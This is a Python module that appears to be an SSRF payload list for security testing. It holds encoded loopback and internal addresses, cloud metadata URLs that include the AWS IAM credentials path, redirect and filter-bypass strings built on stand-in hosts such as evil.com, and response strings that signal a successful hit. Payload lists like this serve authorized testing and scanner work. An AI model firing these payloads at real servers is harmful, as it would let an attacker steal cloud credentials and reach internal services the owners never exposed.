"""
SSRF (Server-Side Request Forgery) Payload Dataset
For authorized security testing only.
"""

# Internal/loopback IPs
INTERNAL_IPS = [
    "http://127.0.0.1",
    "http://localhost",
    "http://[::1]",
    "http://0x7f000001",
    "http://2130706433",
    "http://0177.0.0.1",
    "http://127.1",
    "http://0.0.0.0",
    "http://127.0.0.1:22",
    "http://127.0.0.1:3306",
    "http://127.0.0.1:6379",
    "http://127.0.0.1:27017",
    "http://10.0.0.1",
    "http://192.168.1.1",
    "http://172.16.0.1",
]

# Cloud metadata endpoints
CLOUD_METADATA = [
    # AWS
    "http://169.254.169.254/latest/meta-data/",
    "http://169.254.169.254/latest/user-data/",
    "http://169.254.169.254/latest/meta-data/iam/security-credentials/",
    # GCP
    "http://metadata.google.internal/computeMetadata/v1/",
    "http://metadata.google.internal/computeMetadata/v1/project/project-id",
    # Azure
    "http://169.254.169.254/metadata/instance?api-version=2021-02-01",
    # DigitalOcean
    "http://169.254.169.254/metadata/v1.json",
]

# Redirect-based SSRF
REDIRECT_PAYLOADS = [
    "http://evil.com",
    "https://attacker.example.com",
    "//evil.com",
    "/\\evil.com",
    "http://localhost:22",
    "http://127.0.0.1:6379",
    "http://127.0.0.1:3000",
    "http://evil.com%00.example.com",
    "http://evil.com?.example.com",
    "http://evil.com#.example.com",
]

# Response indicators for successful SSRF
INDICATORS = [
    "ami-id", "instance-id", "root:x:",
    "localhost", "meta-data", "computeMetadata",
    "iam/security-credentials", "security-credentials",
    "127.0.0.1", "internal server",
    "connection refused", "SSH-2.0",
]
